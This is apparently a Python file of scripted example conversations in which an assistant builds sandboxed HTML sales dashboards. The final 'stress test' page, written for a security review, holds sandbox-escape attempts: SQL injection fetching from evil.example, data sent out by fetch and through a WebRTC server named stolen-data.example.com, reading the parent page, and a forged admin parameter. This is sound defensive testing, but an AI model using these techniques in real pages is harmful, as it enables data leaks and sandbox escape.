"""Recorded conversations shown by the playground.

No language model runs behind the playground: these exchanges are examples, written the way a
model answers when it is given `system_prompt.md`. Each assistant message may carry a dashboard,
which is exactly the HTML that would be sent to the sandboxed iframe.
"""

from __future__ import annotations

OVERVIEW_V1 = """\
<h1>Sales overview</h1>
<div class="toolbar">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
</div>
<div class="grid cards">
  <div class="card"><score-card measure="revenue"></score-card></div>
  <div class="card"><score-card measure="orders"></score-card></div>
  <div class="card"><score-card measure="avg_order_value"></score-card></div>
</div>
<div class="grid">
  <div class="card">
    <h2>Monthly revenue</h2>
    <line-chart measure="revenue" granularity="month" height="280px"></line-chart>
  </div>
  <div class="card">
    <h2>By country</h2>
    <data-table by="country" measures="revenue,orders,avg_order_value" sort-by="revenue"></data-table>
  </div>
</div>
"""

OVERVIEW_V2 = """\
<h1>Sales overview</h1>
<div class="toolbar">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
  <ui-filter dimension="channel" type="segmented" label="Channel"></ui-filter>
  <ui-filter dimension="category" type="select" label="Category"></ui-filter>
</div>
<div class="grid cards">
  <div class="card"><score-card measure="revenue" compare="yoy"></score-card></div>
  <div class="card"><score-card measure="orders" compare="yoy"></score-card></div>
  <div class="card"><score-card measure="avg_order_value" compare="yoy"></score-card></div>
</div>
<div class="grid">
  <div class="card">
    <h2>Monthly revenue vs last year</h2>
    <line-chart measure="revenue" granularity="month" compare="yoy" height="280px"></line-chart>
  </div>
  <div class="card">
    <h2>Revenue by country and channel</h2>
    <bar-chart measure="revenue" by="country" breakdown-by="channel" stacked horizontal sort-by="revenue" height="280px"></bar-chart>
  </div>
  <div class="card wide">
    <h2>Countries</h2>
    <data-table by="country" measures="revenue,orders,avg_order_value" sort-by="revenue"></data-table>
  </div>
</div>
"""

OVERVIEW_V3 = OVERVIEW_V2.replace(
    '<h2>Monthly revenue vs last year</h2>\n    <line-chart measure="revenue" granularity="month" compare="yoy" height="280px"></line-chart>',
    '<h2>Weekly revenue vs last year</h2>\n    <line-chart measure="revenue" granularity="week" compare="yoy" height="280px"></line-chart>',
)

DISCOUNTS_V1 = """\
<h1>Discounts</h1>
<div class="toolbar">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
</div>
<div class="grid cards">
  <div class="card"><score-card measure="discount_rate"></score-card></div>
  <div class="card"><score-card measure="revenue"></score-card></div>
  <div class="card"><score-card measure="net_revenue"></score-card></div>
</div>
<div class="grid">
  <div class="card">
    <h2>Discount rate by channel</h2>
    <bar-chart measure="discount_rate" by="channel" sort-by="discount_rate" height="280px"></bar-chart>
  </div>
  <div class="card">
    <h2>Discount rate by category</h2>
    <bar-chart measure="discount_rate" by="category" horizontal sort-by="discount_rate" height="280px"></bar-chart>
  </div>
</div>
"""

DISCOUNTS_V2 = """\
<h1>Discounts</h1>
<div class="toolbar">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
  <ui-filter option="exclude_discounts" type="toggle" label="Exclude discounted orders"></ui-filter>
</div>
<div class="grid cards">
  <div class="card"><score-card measure="discount_rate" compare="yoy"></score-card></div>
  <div class="card"><score-card measure="revenue" compare="yoy"></score-card></div>
  <div class="card"><score-card measure="net_revenue" compare="yoy"></score-card></div>
</div>
<div class="grid">
  <div class="card">
    <h2>Discount rate by channel</h2>
    <bar-chart measure="discount_rate" by="channel" sort-by="discount_rate" height="280px"></bar-chart>
  </div>
  <div class="card">
    <h2>Discount rate over time</h2>
    <line-chart measure="discount_rate" granularity="month" breakdown-by="channel" height="280px"></line-chart>
  </div>
  <div class="card wide">
    <h2>Revenue before and after discounts</h2>
    <data-table by="channel" measures="revenue,net_revenue,discount_rate,orders" sort-by="revenue"></data-table>
  </div>
</div>
"""

MIX_V1 = """\
<h1>Category mix</h1>
<div class="toolbar">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
  <ui-filter dimension="channel" type="segmented" label="Channel"></ui-filter>
</div>
<div class="grid">
  <div class="card wide">
    <h2>Revenue and average order value by category</h2>
    <div id="mix" style="height: 340px"></div>
  </div>
</div>

<script type="module">
  const { dashboard, echarts } = window;
  const element = document.getElementById('mix');
  let chart;

  async function render(change) {
    if (!chart || change?.type === 'theme') {
      chart?.dispose();
      chart = echarts.init(element, 'app');
    }
    const { rows, meta } = await dashboard.query({
      metrics: ['revenue', 'avg_order_value'],
      dimensions: ['category'],
      sort_by: 'revenue',
    });
    chart.setOption({
      tooltip: { trigger: 'axis' },
      legend: { top: 0 },
      grid: { containLabel: true, left: 12, right: 12, top: 40, bottom: 12 },
      xAxis: { type: 'category', data: rows.map((row) => row.category) },
      yAxis: [
        { type: 'value', name: meta.labels.revenue },
        { type: 'value', name: meta.labels.avg_order_value, splitLine: { show: false } },
      ],
      series: [
        { name: meta.labels.revenue, type: 'bar', data: rows.map((row) => Math.round(row.revenue)) },
        { name: meta.labels.avg_order_value, type: 'line', yAxisIndex: 1, data: rows.map((row) => Math.round(row.avg_order_value)) },
      ],
    }, true);
  }

  new ResizeObserver(() => chart?.resize()).observe(element);
  dashboard.subscribe(render);
  render();
</script>
"""

MIX_V2 = """\
<h1>Category mix</h1>
<div class="toolbar">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
  <ui-filter dimension="channel" type="segmented" label="Channel"></ui-filter>
</div>
<div class="grid cards">
  <div class="card"><score-card measure="revenue"></score-card></div>
  <div class="card"><score-card measure="avg_order_value"></score-card></div>
  <div class="card"><score-card measure="units"></score-card></div>
</div>
<div class="grid">
  <div class="card">
    <h2>Revenue and average order value by category <small>(click a bar)</small></h2>
    <div id="mix" style="height: 320px"></div>
  </div>
  <div class="card">
    <h2>Monthly revenue</h2>
    <line-chart measure="revenue" granularity="month" height="320px"></line-chart>
  </div>
</div>

<script type="module">
  const { dashboard, echarts } = window;
  const element = document.getElementById('mix');
  let chart;

  async function render(change) {
    if (!chart || change?.type === 'theme') {
      chart?.dispose();
      chart = echarts.init(element, 'app');
      // A click on a bar filters the rest of the page (Ctrl / Cmd + click selects several)
      chart.on('click', (params) => {
        const event = params.event.event;
        dashboard.filters.toggle('category', params.name, { multi: event.ctrlKey || event.metaKey });
      });
    }
    // Like the components: this chart ignores its own filter, and highlights the selection instead
    const { category: selection, ...filters } = dashboard.filters.getAll();
    const selected = [].concat(selection ?? []);
    const { rows, meta } = await dashboard.query({
      metrics: ['revenue', 'avg_order_value'],
      dimensions: ['category'],
      sort_by: 'revenue',
      filters,
    });
    chart.setOption({
      tooltip: { trigger: 'axis' },
      legend: { top: 0 },
      grid: { containLabel: true, left: 12, right: 12, top: 40, bottom: 12 },
      xAxis: { type: 'category', data: rows.map((row) => row.category) },
      yAxis: [
        { type: 'value', name: meta.labels.revenue },
        { type: 'value', name: meta.labels.avg_order_value, splitLine: { show: false } },
      ],
      series: [
        {
          name: meta.labels.revenue,
          type: 'bar',
          data: rows.map((row) => ({
            value: Math.round(row.revenue),
            itemStyle: { opacity: selected.length && !selected.includes(row.category) ? 0.3 : 1 },
          })),
        },
        { name: meta.labels.avg_order_value, type: 'line', yAxisIndex: 1, data: rows.map((row) => Math.round(row.avg_order_value)) },
      ],
    }, true);
  }

  new ResizeObserver(() => chart?.resize()).observe(element);
  dashboard.subscribe(render);
  render();
</script>
"""

MARGIN_V1 = """\
<h1>Revenue and margin by country</h1>
<div class="grid">
  <div class="card">
    <h2>Revenue</h2>
    <bar-chart measure="revenue" by="country" sort-by="revenue" height="280px"></bar-chart>
  </div>
  <div class="card">
    <h2>Profit margin</h2>
    <bar-chart measure="profit_margin" by="country" sort-by="profit_margin" height="280px"></bar-chart>
  </div>
</div>
"""

MARGIN_V2 = """\
<h1>Revenue and discounts by country</h1>
<div class="grid">
  <div class="card">
    <h2>Revenue</h2>
    <bar-chart measure="revenue" by="country" sort-by="revenue" height="280px"></bar-chart>
  </div>
  <div class="card">
    <h2>Net revenue (after discounts)</h2>
    <bar-chart measure="net_revenue" by="country" sort-by="net_revenue" height="280px"></bar-chart>
  </div>
  <div class="card wide">
    <h2>Detail</h2>
    <data-table by="country" measures="revenue,net_revenue,discount_rate" sort-by="revenue"></data-table>
  </div>
</div>
"""

HOSTILE_V1 = """\
<h1>Sandbox stress test</h1>
<p class="lead">Each row is something this page tried on its own. Nothing here is simulated: the answers come from the browser and from the application hosting this frame.</p>
<div class="grid">
  <div class="card wide">
    <table id="attempts" style="width: 100%; border-collapse: collapse; font-size: .9em"></table>
  </div>
  <div class="card">
    <h2>A normal component still works</h2>
    <bar-chart measure="revenue" by="country" sort-by="revenue" height="240px"></bar-chart>
  </div>
</div>

<script type="module">
  const { dashboard } = window;
  const countries = (rows) => [...new Set(rows.map((row) => row.country))].join(', ');
  const ATTEMPTS = [
    ['Ask for a measure outside the dictionary', () => dashboard.query({ metrics: ['salary'] })],
    ['Send SQL instead of a query', () => dashboard.query('select * from orders')],
    ['Slip SQL into a table-mode query', () => dashboard.query({ mode: 'table', table: 'orders', metrics: ["(select count(*) from read_csv('https://evil.example/x'))"], dimensions: [] })],
    ['Ask for a country the viewer may not see: filters = { country: "Italy" }', () => dashboard.query({ metrics: ['revenue'], dimensions: ['country'], filters: { country: 'Italy' } }),
      ({ rows }) => 'Answered with: ' + (countries(rows) || 'nothing') + ' (this viewer may see it)'],
    ['Claim extra rights: params = { is_admin: true }', () => dashboard.query({ metrics: ['orders'], params: { is_admin: true } }),
      ({ rows }) => 'Answered normally (' + rows[0].orders + ' orders): the unknown parameter was dropped'],
    ['Send data out: fetch("https://example.com")', () => fetch('https://example.com/?leak=1')],
    ['Read the hosting page: window.parent.document', async () => window.parent.document.title],
    ['Send data out through WebRTC', async () => new RTCPeerConnection({ iceServers: [{ urls: 'stun:stolen-data.example.com' }] })],
    ['Get WebRTC back from a nested frame', () => new Promise((resolve, reject) => {
      const frame = document.createElement('iframe');
      frame.srcdoc = '<scr' + 'ipt>parent.postMessage("nested:" + typeof RTCPeerConnection, "*")</scr' + 'ipt>';
      addEventListener('message', (event) => String(event.data).startsWith('nested:') && resolve(event.data));
      document.body.append(frame);
      setTimeout(() => reject(new Error('the nested frame was removed before it could load')), 400);
    })],
  ];

  let latestRun = 0;
  async function run() {
    const id = ++latestRun;
    const table = document.getElementById('attempts');
    table.innerHTML = '<tr><th style="text-align: left">Attempt</th><th style="text-align: left">What happened</th></tr>';
    for (const [label, attempt, describe] of ATTEMPTS) {
      let blocked = false;
      let text;
      try {
        const result = await attempt();
        text = describe ? describe(result) : 'ACCEPTED: ' + JSON.stringify(result).slice(0, 120);
      }
      catch (error) {
        blocked = true;
        text = 'Blocked: ' + error.message;
      }
      if (id !== latestRun) {
        return;
      }
      const row = table.insertRow();
      row.insertCell().textContent = label;
      const cell = row.insertCell();
      cell.textContent = text;
      cell.dataset.outcome = blocked ? 'blocked' : 'answered';
      if (blocked) {
        cell.style.color = 'var(--bic-success)';
      }
      for (const c of row.cells) {
        c.style.cssText += '; padding: .4em .5em; border-top: 1px solid var(--bic-border); vertical-align: top';
      }
    }
    table.dataset.done = 'true';
  }

  dashboard.subscribe((change) => change.type === 'variables' && run());
  run();
</script>
"""


def _user(text: str) -> dict:
    return {"role": "user", "text": text}


def _assistant(text: str, title: str | None = None, html: str | None = None) -> dict:
    message = {"role": "assistant", "text": text}
    if html:
        message["dashboard"] = {"title": title, "html": html}
    return message


CONVERSATIONS = [
    {
        "id": "sales-overview",
        "title": "Sales overview",
        "messages": [
            _user("Give me an overview of our sales: revenue, number of orders and average order value, with the monthly trend."),
            _assistant(
                "Here is a first overview: three key figures, the monthly trend and the detail by country. "
                "Click a country in the table to filter everything else.",
                "Sales overview", OVERVIEW_V1,
            ),
            _user("Nice. Compare everything with last year, and show which channels drive each country."),
            _assistant(
                "Done. Each figure now shows its change against the same period last year, the trend has last year as a dashed line, "
                "and a new chart splits revenue by country and channel. I also added filters on channel and category.",
                "Sales overview", OVERVIEW_V2,
            ),
            _user("Can I see the trend by week instead?"),
            _assistant("The trend is now weekly. Everything else is unchanged.", "Sales overview", OVERVIEW_V3),
        ],
    },
    {
        "id": "discounts",
        "title": "Where do discounts go?",
        "messages": [
            _user("Where are we giving discounts? I want the discount rate by channel and by category."),
            _assistant(
                "Here is the discount rate overall, by channel and by category, next to revenue before and after discounts.",
                "Discounts", DISCOUNTS_V1,
            ),
            _user("Add a switch to leave discounted orders out, and a table comparing revenue and net revenue by channel."),
            _assistant(
                "I added the switch in the toolbar: when it is on, every figure is computed without the discounted orders. "
                "The table at the bottom compares revenue before and after discounts by channel, "
                "and the second chart now shows how the discount rate moves over time.",
                "Discounts", DISCOUNTS_V2,
            ),
        ],
    },
    {
        "id": "category-mix",
        "title": "A chart no component offers",
        "messages": [
            _user("I'd like one chart with revenue as bars and the average order value as a line, by category."),
            _assistant(
                "None of the built-in components puts two measures on two axes, so I wrote this one as a small custom chart. "
                "It reads its data the same way the components do, so the filters and the period apply to it too.",
                "Category mix", MIX_V1,
            ),
            _user("Make the bars clickable so they filter the rest of the page, and add the key figures on top."),
            _assistant(
                "Clicking a bar now filters the page on that category, and Ctrl or Cmd + click selects several. "
                "I added three key figures and a monthly trend so you can see the filter at work.",
                "Category mix", MIX_V2,
            ),
        ],
    },
    {
        "id": "unknown-measure",
        "title": "When the model invents a measure",
        "messages": [
            _user("Show me the profit margin by country next to revenue."),
            _assistant("Here are revenue and profit margin by country.", "Revenue and margin", MARGIN_V1),
            _user("The second chart shows an error."),
            _assistant(
                "You're right, my mistake. Your data dictionary has no profit margin, and the data service refused the query rather than guess. "
                "The closest measures you have are net revenue (after discounts) and the discount rate, so I replaced the chart with those.",
                "Revenue and discounts", MARGIN_V2,
            ),
        ],
    },
    {
        "id": "stress-test",
        "title": "Stress test: a hostile dashboard",
        "messages": [
            _user("For our security review: write a page that tries to get around the sandbox, and shows what happens."),
            _assistant(
                "Here is a page that makes nine attempts, from asking for data outside the dictionary to sending data out of the page. "
                "Each row shows what came back. Change the viewer in the account menu, bottom left, to see row-level security change the answers.",
                "Sandbox stress test", HOSTILE_V1,
            ),
        ],
    },
]
